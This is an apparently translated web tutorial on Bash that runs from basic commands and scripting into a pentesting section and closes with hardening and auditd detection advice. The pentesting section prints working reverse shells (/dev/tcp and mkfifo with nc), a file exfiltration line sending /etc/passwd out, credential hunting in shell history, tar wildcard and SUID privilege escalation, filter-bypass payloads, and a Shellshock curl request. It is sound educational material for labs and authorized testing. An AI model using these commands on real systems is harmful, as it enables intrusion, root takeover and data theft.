---
title: "Bash: What It Is, Commands, Scripts and Pentest Use"
description: "Bash explained: what it is, basic commands, scripts with if, for and arrays, plus reverse shells, mistakes that lead to root and how to write safer scripts."
image: /bash-linux-guida-completa.webp
draft: false
date: 2027-01-01
categories:
  - linux
subcategories:
  - filesystem
tags:
  - bash
  - shell
  - linux
  - terminale
  - sysadmin
slug: bash
keyword: bash
ai_label: translated
---
**Bash is the most widely used shell on Linux: the program that reads the commands you type in the terminal and runs them.** You'll start with the basic commands and move on to writing real scripts. Then the offensive side: reverse shells, root scripts that can be exploited, and filters to get around in a lab. Finally, how to close those holes.

## What is the Bash shell?

Bash is a program that reads a command, runs it and shows you the result. The name stands for **Bourne-Again Shell**. Programs like this are called **shells**, and Bash is the most popular one on Linux: you'll find it already installed on Ubuntu, Debian, Kali and almost everywhere else.

It's also a language. You can put the commands you type by hand into a text file, add conditions and loops, and run them all together. That file is a **Bash script**.

### The difference between terminal, shell and Bash

They are three different things that open together, which is why people mix them up:

![From the command you type to the system that runs it](data:image/svg+xml;base64,PHN2ZyB2aWV3Qm94PSIwIDAgNTYwIDM3NyIgeG1sbnM9Imh0dHA6Ly93d3cudzMub3JnLzIwMDAvc3ZnIiBmb250LWZhbWlseT0iQXJpYWwsIEhlbHZldGljYSwgc2Fucy1zZXJpZiIgZGF0YS1zcGVjPSJbJnF1b3Q7ZmxvdyZxdW90OywgWyZxdW90O1Rlcm1pbmFsIHwgVGhlIHdpbmRvdyB3aGVyZSB5b3UgdHlwZSBhbmQgcmVhZCZxdW90OywgJnF1b3Q7QmFzaCB8IFRoZSBzaGVsbDogdW5kZXJzdGFuZHMgdGhlIGNvbW1hbmQgYW5kIHJ1bnMgaXQmcXVvdDssICZxdW90O0xpbnV4IHwgVGhlIHN5c3RlbSB0aGF0IHJ1bnMgdGhlIHByb2dyYW0mcXVvdDtdXSI+CiAgPGRlZnM+CiAgICA8bWFya2VyIGlkPSJhcnJvdyIgdmlld0JveD0iMCAwIDEwIDEwIiByZWZYPSI5IiByZWZZPSI1IiBtYXJrZXJXaWR0aD0iOCIgbWFya2VySGVpZ2h0PSI4IiBvcmllbnQ9ImF1dG8tc3RhcnQtcmV2ZXJzZSI+CiAgICAgIDxwYXRoIGQ9Ik0wLDAgTDEwLDUgTDAsMTAgeiIgZmlsbD0iI2ZmZmZmZiIvPgogICAgPC9tYXJrZXI+CiAgICA8bWFya2VyIGlkPSJhcnJvd1JlZCIgdmlld0JveD0iMCAwIDEwIDEwIiByZWZYPSI5IiByZWZZPSI1IiBtYXJrZXJXaWR0aD0iOCIgbWFya2VySGVpZ2h0PSI4IiBvcmllbnQ9ImF1dG8tc3RhcnQtcmV2ZXJzZSI+CiAgICAgIDxwYXRoIGQ9Ik0wLDAgTDEwLDUgTDAsMTAgeiIgZmlsbD0iI2ZmMDEwMyIvPgogICAgPC9tYXJrZXI+CiAgPC9kZWZzPgogIDxyZWN0IHdpZHRoPSI1NjAiIGhlaWdodD0iMzc3IiBmaWxsPSIjNmIwMDAxIi8+CiAgPHJlY3QgeD0iMjQiIHk9IjI0IiB3aWR0aD0iNTEyIiBoZWlnaHQ9IjgzIiByeD0iOCIgZmlsbD0iIzAwMDAwMCIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjIiLz4KICA8dGV4dCB4PSIyODAiIHk9IjYyIiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjI0IiBmb250LXdlaWdodD0iNzAwIiBmaWxsPSIjZmZmZmZmIj4xLiBUZXJtaW5hbDwvdGV4dD4KICA8dGV4dCB4PSIyODAiIHk9Ijg4IiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjE5IiBmb250LXdlaWdodD0iNDAwIiBmaWxsPSIjZmZmZmZmIj5UaGUgd2luZG93IHdoZXJlIHlvdSB0eXBlIGFuZCByZWFkPC90ZXh0PgogIDxsaW5lIHgxPSIyODAiIHkxPSIxMDciIHgyPSIyODAiIHkyPSIxNDUiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIzIiBtYXJrZXItZW5kPSJ1cmwoI2Fycm93KSIvPgogIDxyZWN0IHg9IjI0IiB5PSIxNDciIHdpZHRoPSI1MTIiIGhlaWdodD0iODMiIHJ4PSI4IiBmaWxsPSIjMDAwMDAwIiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMiIvPgogIDx0ZXh0IHg9IjI4MCIgeT0iMTg1IiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjI0IiBmb250LXdlaWdodD0iNzAwIiBmaWxsPSIjZmZmZmZmIj4yLiBCYXNoPC90ZXh0PgogIDx0ZXh0IHg9IjI4MCIgeT0iMjExIiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjE5IiBmb250LXdlaWdodD0iNDAwIiBmaWxsPSIjZmZmZmZmIj5UaGUgc2hlbGw6IHVuZGVyc3RhbmRzIHRoZSBjb21tYW5kIGFuZCBydW5zIGl0PC90ZXh0PgogIDxsaW5lIHgxPSIyODAiIHkxPSIyMzAiIHgyPSIyODAiIHkyPSIyNjgiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIzIiBtYXJrZXItZW5kPSJ1cmwoI2Fycm93KSIvPgogIDxyZWN0IHg9IjI0IiB5PSIyNzAiIHdpZHRoPSI1MTIiIGhlaWdodD0iODMiIHJ4PSI4IiBmaWxsPSIjMDAwMDAwIiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMiIvPgogIDx0ZXh0IHg9IjI4MCIgeT0iMzA4IiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjI0IiBmb250LXdlaWdodD0iNzAwIiBmaWxsPSIjZmZmZmZmIj4zLiBMaW51eDwvdGV4dD4KICA8dGV4dCB4PSIyODAiIHk9IjMzNCIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIxOSIgZm9udC13ZWlnaHQ9IjQwMCIgZmlsbD0iI2ZmZmZmZiI+VGhlIHN5c3RlbSB0aGF0IHJ1bnMgdGhlIHByb2dyYW08L3RleHQ+Cjwvc3ZnPgo=)

The terminal is the screen, the shell is what listens to you, and Bash is one of the possible shells. To find out which one you're using:

```bash
# The shell assigned to your user
echo $SHELL

# The Bash version
bash --version
```

### Zsh vs Bash: what's the difference?

| Shell | Where you find it | When it matters |
| --- | --- | --- |
| Bash | Almost all Linux distributions | The normal choice for scripts |
| sh | Everywhere. On Ubuntu it's a link to `dash` | Basic scripts and minimal systems |
| Zsh | macOS and Kali Linux | Handy for interactive use, with more suggestions |

The difference that really trips people up is between Bash and `sh`. Arrays, double brackets `[[ ]]` and `/dev/tcp` connections don't exist in `dash`. If a command copied from a guide fails for no reason, it's often being read by `sh`: type `bash` and try again.

Oh My Bash and Oh My Zsh aren't separate shells. They're collections of themes and shortcuts you add to the one you already have.

### Git Bash and Bash on Windows

On Windows you have two options, and they serve different purposes.

- **Git Bash** comes with Git for Windows. It's an emulation: you get Git and the most common commands, but you're always working on Windows. Fine for repositories and small scripts.
- **WSL** installs a real Linux inside Windows, Ubuntu by default. It's the right choice for learning Bash and for security tools.

To set up WSL, open PowerShell as administrator, run this command and restart:

```powershell
wsl --install
```

### Git Bash download and first steps

For the Git Bash download, get Git for Windows from `gitforwindows.org`, or install it from PowerShell:

```powershell
winget install --id Git.Git -e --source winget
```

Then open **Git Bash** from the Start menu, or right-click a folder. At first two things trip people up: drives are written differently, so `C:\Users` becomes `/c/Users`, and to paste you use Shift+Ins, not Ctrl+V.

```bash
cd /c/Users
ls -la
git --version
```

When you test a Windows machine, look for this installation: it comes with `bash`, `ssh` and `curl`, real programs the company has already approved.

## Bash commands to know first

These get you moving around the system, reading files and finding what you need:

| Command | What it does |
| --- | --- |
| `pwd` | Shows which folder you're in |
| `ls -la` | Lists files, including hidden ones, with permissions |
| `cd /etc` | Goes into a folder |
| `cat file.txt` | Shows a file |
| `cp`, `mv`, `rm` | Copies, moves, deletes |
| `grep testo file.txt` | Searches for text in a file |
| `chmod +x script.sh` | Makes a file executable |
| `man bash` | Opens the Bash manual |

`rm` has no trash can: whatever you delete is gone. For the full list, see our list of the 100 most used Linux commands.

### Pipes and redirection: chaining commands

The **pipe** (`|`) passes the output of one command to the next. **Redirection** (`>`) sends it to a file. Three channels have numbers: 0 is input, 1 is output, 2 is errors.

```bash
# Only the lines containing bash
cat /etc/passwd | grep bash

# Saves the output (overwrites the file)
ls > list.txt

# Appends to the end, without deleting
ls >> list.txt

# Output and errors in the same file
ls /etc /missing > all.txt 2>&1

# Discards the errors
find / -name "*.conf" 2>/dev/null
```

To chain commands: `&&` runs the second command only if the first succeeds, `||` only if it fails, and `;` runs it either way.

## Bash script: write your first one

Create a file `hello.sh` with this inside:

```bash
#!/bin/bash
# Greets the named person
name="$1"
echo "Hello $name"
```

The first line is called the **shebang** and tells the system which program should read the file: `/bin/bash` is the path to Bash. Lines starting with `#` are comments. `$1` is the first word you type after the script name. Make it executable and run it:

```bash
chmod +x hello.sh
./hello.sh Marta
```

```text
Hello Marta
```

The `./` is needed because Bash only looks for programs in the folders listed in the `PATH` variable, and the folder you're in usually isn't one of them.

### Variables, quotes and input

You create a variable with no spaces around the equals sign and read it with a dollar sign. Quotes decide how it's read:

```bash
name="Hackita"

# Prints: Hello Hackita
echo "Hello $name"

# Prints: Hello $name
echo 'Hello $name'

# Stores a command's output in a variable
today=$(date +%F)

# Asks the script user for a value
read -rp "Address: " ip
```

Get in the habit of always writing `"$name"`, with double quotes. Without them, a name with a space becomes two names. In our test, `ls` on `report finale.txt` searched for two different files and found neither. Later you'll see that the same mistake can open a door for an attacker.

#### Special variables: what $$, $? and $@ mean

Bash fills some of these on its own. With the script run as `./script.sh uno due`:

| Variable | What it holds |
| --- | --- |
| `$$` | The PID (process ID) of the current shell |
| `$?` | The exit status of the last command: 0 means success |
| `$0` | The name of the script |
| `$#` | How many values you passed, here 2 |
| `$@` | All the values; always write it in double quotes |
| `$!` | The PID of the last command sent to the background |

`$$` often shows up in temporary file names, for example `/tmp/work.$$`. It's a bad habit: the number can be guessed, and another user can create that file first. Use `mktemp` instead.

### Arrays in Bash

An array is a list inside a single variable. Counting starts at zero:

```bash
hosts=(web01 web02 db01)

# The first element: web01
echo "${hosts[0]}"

# How many there are: 3
echo "${#hosts[@]}"

for host in "${hosts[@]}"; do
  echo "$host"
done
```

### Bash if, elif, else

The space after `[[` and before `]]` is mandatory. It's the first thing to check when an `if` doesn't work.

```bash
file="$1"

if [[ -f "$file" ]]; then
  echo "It is a file"
elif [[ -d "$file" ]]; then
  echo "It is a folder"
else
  echo "Not found"
fi
```

| Condition | True when |
| --- | --- |
| `-f` | The file exists and is a regular file |
| `-d` | It exists and is a folder |
| `-z` | The string is empty |
| `==` and `!=` | The strings are equal or different |
| `-eq`, `-gt`, `-lt` | Numbers: equal, greater than, less than |

### Bash for loop, while and until

`for` loops over each item, `while` runs while a condition is true, and `until` runs until it becomes true:

```bash
# Ten times
for i in {1..10}; do
  echo "$i"
done

# Every text file in the folder
for f in *.txt; do
  echo "$f"
done

# A file read line by line
while IFS= read -r host; do
  echo "$host"
done < hosts.txt

# Until zero
n=3
until [[ $n -eq 0 ]]; do
  n=$((n-1))
done
```

Don't write `for f in $(ls *.txt)`: a file with a space in its name gets split in two. `*.txt` on its own does the right thing.

### Functions

A function gives a name to a group of commands. Inside it, `$1` is the first value you pass to it, and `local` keeps the variable inside the function:

```bash
greet() {
  local name="$1"
  echo "Hello $name"
}

greet Marta
```

### Stopping on errors: Bash set, trap and exit codes

Every command ends with a number, the **exit code**: 0 means success, anything else is a problem. You read it with `echo $?`. By default Bash keeps going after an error. These lines at the top of the script make it stricter:

```bash
#!/bin/bash
set -euo pipefail

tmp=$(mktemp)
trap 'rm -f "$tmp"' EXIT
```

- `-e` stops at the first command that fails, except in special cases such as commands inside an `if`.
- `-u` stops if you use a variable that doesn't exist.
- `pipefail` catches errors in the middle of a pipe: without it, `false | true` reports success.
- `trap ... EXIT` deletes the temporary file no matter how things end.

Before running a script, run it through **ShellCheck** with `shellcheck script.sh`: it finds missing quotes on its own. To see every line as it runs, use `bash -x script.sh`.

## Bash in pentesting

On a compromised Linux server, Bash is almost always there, and it doesn't trigger alarms just by existing. That's why it's an attacker's first tool: MITRE catalogs it as technique T1059.004. The commands below are for labs, CTFs and tests authorized in writing.

### Reverse shell with Bash

In a **reverse shell**, the compromised machine connects back to yours. It often works because firewalls check incoming connections more closely than outgoing ones.

![Reverse shell: the victim is the one opening the connection](data:image/svg+xml;base64,PHN2ZyB2aWV3Qm94PSIwIDAgNTYwIDMyMCIgeG1sbnM9Imh0dHA6Ly93d3cudzMub3JnLzIwMDAvc3ZnIiBmb250LWZhbWlseT0iQXJpYWwsIEhlbHZldGljYSwgc2Fucy1zZXJpZiIgZGF0YS1zcGVjPSJbJnF1b3Q7c2VxdWVuY2UmcXVvdDssIFsmcXVvdDtBdHRhY2tlciB8IENvbXByb21pc2VkIHNlcnZlciZxdW90OywgJnF1b3Q7ISAyICZndDsgMSB8IE9wZW5zIGEgY29ubmVjdGlvbiB0byB0aGUgYXR0YWNrZXImcXVvdDssICZxdW90OzEgJmd0OyAyIHwgU2VuZHMgYSBjb21tYW5kLCBzdWNoIGFzIGlkJnF1b3Q7LCAmcXVvdDsyICZndDsgMSB8IFJldHVybnMgdGhlIHJlc3VsdCZxdW90O11dIj4KICA8ZGVmcz4KICAgIDxtYXJrZXIgaWQ9ImFycm93IiB2aWV3Qm94PSIwIDAgMTAgMTAiIHJlZlg9IjkiIHJlZlk9IjUiIG1hcmtlcldpZHRoPSI4IiBtYXJrZXJIZWlnaHQ9IjgiIG9yaWVudD0iYXV0by1zdGFydC1yZXZlcnNlIj4KICAgICAgPHBhdGggZD0iTTAsMCBMMTAsNSBMMCwxMCB6IiBmaWxsPSIjZmZmZmZmIi8+CiAgICA8L21hcmtlcj4KICAgIDxtYXJrZXIgaWQ9ImFycm93UmVkIiB2aWV3Qm94PSIwIDAgMTAgMTAiIHJlZlg9IjkiIHJlZlk9IjUiIG1hcmtlcldpZHRoPSI4IiBtYXJrZXJIZWlnaHQ9IjgiIG9yaWVudD0iYXV0by1zdGFydC1yZXZlcnNlIj4KICAgICAgPHBhdGggZD0iTTAsMCBMMTAsNSBMMCwxMCB6IiBmaWxsPSIjZmYwMTAzIi8+CiAgICA8L21hcmtlcj4KICA8L2RlZnM+CiAgPHJlY3Qgd2lkdGg9IjU2MCIgaGVpZ2h0PSIzMjAiIGZpbGw9IiM2YjAwMDEiLz4KICA8bGluZSB4MT0iMTQ2IiB5MT0iNzUiIHgyPSIxNDYiIHkyPSIzMDgiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIxIiBzdHJva2UtZGFzaGFycmF5PSI2LDQiLz4KICA8bGluZSB4MT0iNDE0IiB5MT0iNzUiIHgyPSI0MTQiIHkyPSIzMDgiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIxIiBzdHJva2UtZGFzaGFycmF5PSI2LDQiLz4KICA8cmVjdCB4PSI5OS40NzUiIHk9Ijg5IiB3aWR0aD0iMzYxLjA1IiBoZWlnaHQ9IjM1IiByeD0iNiIgZmlsbD0iIzAwMDAwMCIvPgogIDx0ZXh0IHg9IjI4MCIgeT0iMTExIiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjE4IiBmb250LXdlaWdodD0iNzAwIiBmaWxsPSIjZmYwMTAzIj4xLiBPcGVucyBhIGNvbm5lY3Rpb24gdG8gdGhlIGF0dGFja2VyPC90ZXh0PgogIDxsaW5lIHgxPSI0MTQiIHkxPSIxMzgiIHgyPSIxNTAiIHkyPSIxMzgiIHN0cm9rZT0iI2ZmMDEwMyIgc3Ryb2tlLXdpZHRoPSIzIiBtYXJrZXItZW5kPSJ1cmwoI2Fycm93UmVkKSIvPgogIDxyZWN0IHg9IjEyMS40MzEiIHk9IjE2MiIgd2lkdGg9IjMxNy4xMzciIGhlaWdodD0iMzUiIHJ4PSI2IiBmaWxsPSIjMDAwMDAwIi8+CiAgPHRleHQgeD0iMjgwIiB5PSIxODQiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMTgiIGZvbnQtd2VpZ2h0PSI2MDAiIGZpbGw9IiNmZmZmZmYiPjIuIFNlbmRzIGEgY29tbWFuZCwgc3VjaCBhcyBpZDwvdGV4dD4KICA8bGluZSB4MT0iMTQ2IiB5MT0iMjExIiB4Mj0iNDEwIiB5Mj0iMjExIiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMyIgbWFya2VyLWVuZD0idXJsKCNhcnJvdykiLz4KICA8cmVjdCB4PSIxNzMuMjQxIiB5PSIyMzUiIHdpZHRoPSIyMTMuNTE4IiBoZWlnaHQ9IjM1IiByeD0iNiIgZmlsbD0iIzAwMDAwMCIvPgogIDx0ZXh0IHg9IjI4MCIgeT0iMjU3IiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjE4IiBmb250LXdlaWdodD0iNjAwIiBmaWxsPSIjZmZmZmZmIj4zLiBSZXR1cm5zIHRoZSByZXN1bHQ8L3RleHQ+CiAgPGxpbmUgeDE9IjQxNCIgeTE9IjI4NCIgeDI9IjE1MCIgeTI9IjI4NCIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjMiIG1hcmtlci1lbmQ9InVybCgjYXJyb3cpIi8+CiAgPHJlY3QgeD0iMjAiIHk9IjI0IiB3aWR0aD0iMjUyIiBoZWlnaHQ9IjUxIiByeD0iOCIgZmlsbD0iIzAwMDAwMCIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjIiLz4KICA8dGV4dCB4PSIxNDYiIHk9IjU2LjUiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMjAiIGZvbnQtd2VpZ2h0PSI3MDAiIGZpbGw9IiNmZmZmZmYiPkF0dGFja2VyPC90ZXh0PgogIDxyZWN0IHg9IjI4OCIgeT0iMjQiIHdpZHRoPSIyNTIiIGhlaWdodD0iNTEiIHJ4PSI4IiBmaWxsPSIjMDAwMDAwIiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMiIvPgogIDx0ZXh0IHg9IjQxNCIgeT0iNTYuNSIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIyMCIgZm9udC13ZWlnaHQ9IjcwMCIgZmlsbD0iI2ZmZmZmZiI+Q29tcHJvbWlzZWQgc2VydmVyPC90ZXh0Pgo8L3N2Zz4K)

First start listening, then run the second line on the target:

```bash
# On your machine
nc -lvnp <PORT>

# On the target
bash -c 'bash -i >& /dev/tcp/<IP>/<PORT> 0>&1'
```

```text
Listening on 0.0.0.0 4444
Connection received on 127.0.0.1 38740
bash: no job control in this shell
prova@vm:~$ id
uid=30033(prova) gid=30033(prova) groups=30033(prova)
```

`/dev/tcp` isn't a file: it's Bash opening a connection when it sees that path. `>&` sends output and errors there, and `0>&1` takes commands from there. The outer `bash -c` is needed because the command is often read by `sh`, which replies like this:

```text
sh: 1: cannot create /dev/tcp/127.0.0.1/8099: Directory nonexistent
```

If Bash isn't there but `nc` is, use a named pipe:

```bash
rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc <IP> <PORT> >/tmp/f
```

If nothing comes through, try a port that's usually allowed out, such as 443 or 80.

### Stabilizing the shell (TTY)

A freshly caught shell is awkward: Ctrl+C kills it, `su` sometimes refuses to start, and the arrow keys don't work. It's missing a **TTY**, a real terminal. Here's how to give it one:

1. On the target: `python3 -c 'import pty; pty.spawn("/bin/bash")'`. Without Python: `script /dev/null -qc /bin/bash`.
2. Press Ctrl+Z to pause the shell and go back to your machine.
3. On your machine: `stty raw -echo; fg`. Press Enter.
4. On the target: `export TERM=xterm-256color`, then `stty rows <ROWS> columns <COLUMNS>` with the numbers that `stty size` gives you in another terminal on your machine.

### Checking ports and moving files without installing anything

[Nmap](/en/articles/nmap/) is usually missing on the target. Bash can already test a port and send a file:

```bash
# Open ports on an internal machine
for p in 22 80 443 445 3306 8080; do
  timeout 1 bash -c "echo > /dev/tcp/<IP>/$p" 2>/dev/null && echo "$p open"
done

# On your machine: listen
nc -lvnp <PORT> > loot.txt

# On the target: send
cat /etc/passwd > /dev/tcp/<IP>/<PORT>
```

The transfer travels in clear text. In a real test, copy customer data only if the contract allows it, and only encrypted.

### What to look for as soon as you get in

Three quick checks before you run noisy tools:

```bash
# Passwords typed on the command line
grep -Ein "pass|-p|ssh |token|key" ~/.bash_history

# Scripts you can edit
find / -type f -name "*.sh" -writable 2>/dev/null

# What you can run as root
sudo -l
find / -perm -4000 -type f 2>/dev/null
```

Command history is often the shortest route. In our lab example:

```text
2:mysql -u root -pEstate2024 clienti
3:ssh deploy@10.0.0.7
```

A password and another server to try. For a complete search, move on to Linux enumeration or LinPEAS.

### From a bad script to root

When root runs a script, from `sudo` or from a cron job, every mistake inside that script is a possible privilege escalation. Check it for these six. We tested all of them on Bash 5.2:

| What you find | What you do with it |
| --- | --- |
| `[[ $SECRET == $input ]]` without quotes | Enter `*` as the password and you're in |
| `eval` with a value you control | Add `; id` and it runs |
| `[[ "$n" -eq 0 ]]` with a value you control | `a[$(id >&2)]` runs `id` |
| A command without its full path | Put yours in a folder that comes first in `PATH` |
| `tar czf backup.tgz *` in a folder you can write to | Create files with names that `tar` reads as options |
| A script you can edit | Add a line and wait |

The first one deserves attention, because it looks like correct code:

```bash
#!/bin/bash
read -rsp "Password: " input; echo
if [[ $SECRET == $input ]]; then
  echo "access granted"
fi
```

Inside `[[ ]]`, what comes to the right of `==` without quotes is a pattern, and `*` means “anything.” With `*` we got in. It gets worse: `S*` passes and `A*` doesn't, so by trying one letter at a time you recover the whole password. The fix is two quotes: `"$input"`.

For the wildcard in `tar`, from the folder where root will run the backup:

```bash
echo 'id > /tmp/proof.txt' > run.sh
echo > '--checkpoint=1'
echo > '--checkpoint-action=exec=bash run.sh'
```

Bash replaces `*` with file names, and `tar` treats two of those names as options. If the script uses `./*` the trick doesn't work. Other routes are in the guide to privilege escalation on Linux.

### Bash with SUID and sudo

**SUID** is a permission that runs a program with the rights of its owner. If `bash` has it and belongs to root, this is all you need:

```bash
# Bash with SUID
bash -p

# Bash allowed by sudo
sudo bash
```

```text
uid=30033(prova) gid=30033(prova) euid=0(root) groups=30033(prova)
```

What counts is `euid=0`: you act as root. Without `-p`, Bash drops those rights on its own and you stay the user you were. That's the classic mistake of someone who finds the right file and thinks it doesn't work. For other exploitable programs, see GTFOBins.

### Getting past filters in a command injection

If a site passes your text to a shell but blocks spaces or certain words, Bash accepts many forms of the same command:

```bash
cat${IFS}/etc/passwd
{cat,/etc/passwd}
cat</etc/passwd
c'a't /etc/passwd
w\ho\ami
echo <BASE64> | base64 -d | bash
```

`${IFS}` contains the space, and the quotes and backslashes disappear before execution. For defenders, the lesson is clear: a list of banned words isn't enough. User input must never reach a shell.

### Escaping a restricted shell (rbash)

`rbash` is Bash with restrictions: no `cd`, no `/` in command names, no redirection. See what you still have with `compgen -c` and `echo $PATH`. If one of the allowed commands is another shell, the restrictions end there:

```bash
bash

# Directly at SSH login
ssh user@<IP> -t "bash --noprofile"
```

The same goes for programs that can spawn a shell themselves, such as `vim` or `less`.

### Shellshock (CVE-2014-6271)

Up to version 4.3, Bash executed hidden commands appended to an environment variable. A CGI web page (an old way of letting a script answer web requests) was enough to take control of the server. Today you find it on devices that are never updated and in CTFs.

```bash
# Check on the machine: if it prints VULNERABLE, it is
env x='() { :;}; echo VULNERABLE' bash -c 'echo test'

# Remote check
nmap -sV -p 80 --script http-shellshock --script-args uri=/cgi-bin/status.sh <IP>

# Running a command
curl -H 'User-Agent: () { :; }; echo; /usr/bin/id' http://<IP>/cgi-bin/status.sh
```

On a current version, the first command only prints `test`.

## Defending: safe scripts and checks

Almost all of the attacks above start from a script written in a hurry. For those that run as root:

- **Quotes around every variable**, including on the right side of `==`.
- **No `eval`** with values coming from outside.
- **Check numbers** before using them: `case "$n" in ""|*[!0-9]*) exit 1;; esac`.
- **Full paths** for commands, or `PATH=/usr/bin:/bin` in the first lines.
- **`./*` instead of `*`** when you pass files to a command.
- **Permissions**: scripts and folders must belong to root and be writable only by root.
- **Passwords out of scripts** and off the command line, where they end up in the history and the process list.

Also look for SUID files you don't recognize: a copy of `bash` with that permission is a door left open. Then check `~/.bashrc`: a line added there runs again with every new interactive shell, and it's an easy way to stay in.

### What to check in the logs

Bash history isn't reliable evidence. The user can turn it off or delete it, and with `HISTCONTROL=ignorespace` a single space in front of a command is enough to leave no trace. You need something the user doesn't control, such as `auditd`. This rule logs every program run by the web server user (33 on Debian and Ubuntu):

```bash
sudo auditctl -a always,exit -F arch=b64 -S execve -F uid=33 -k web
sudo ausearch -k web -i
```

- **A shell started by the web server**: `www-data` that launches `bash` or `sh` needs to be explained right away.
- **Bash with an open outbound connection**: it normally doesn't open any. That's the sign of a reverse shell.
- **`base64 -d` followed by `bash`**: someone is hiding a command.

Also block outbound connections the server doesn't need. It's the measure that stops the most reverse shells for the least effort.

## Frequently asked questions about Bash

### Is Bash a programming language?

It's a shell with a scripting language built in: it has variables, conditions, loops and functions. It's great for chaining other programs together. For complex calculations or structured data, Python is the better fit.

### What's the difference between a shell and Bash?

Shell is the category, and Bash is one particular shell. Zsh, Fish and `sh` are shells too.

### What does -f mean in a Bash if?

It checks that the path exists and is a regular file. `if [ -f /etc/passwd ]` is true, but the same test on `/etc` is false because it's a folder: for folders, use `-d`.

### How do I open Bash in a Docker container?

With `docker exec -it <CONTAINER> bash`. If it replies that `bash` doesn't exist, the image is minimal: use `docker exec -it <CONTAINER> sh`.

### How do I create an alias in Bash?

Type `alias ll='ls -la'`. It lasts until you close the terminal. To keep it, add the same line at the end of `~/.bashrc` and open a new terminal.

### How do I get back to Bash if I use Zsh?

To use it just for now, type `bash`, then `exit` to go back. To change your shell for good, use `chsh -s /bin/bash`, then log out and back in.

## Sources

- [bash(1) - Linux manual page](https://man7.org/linux/man-pages/man1/bash.1.html)
- [Install WSL - Microsoft Learn](https://learn.microsoft.com/en-us/windows/wsl/install)
- [Command and Scripting Interpreter: Unix Shell, T1059.004 - MITRE ATT&CK](https://attack.mitre.org/techniques/T1059/004/)
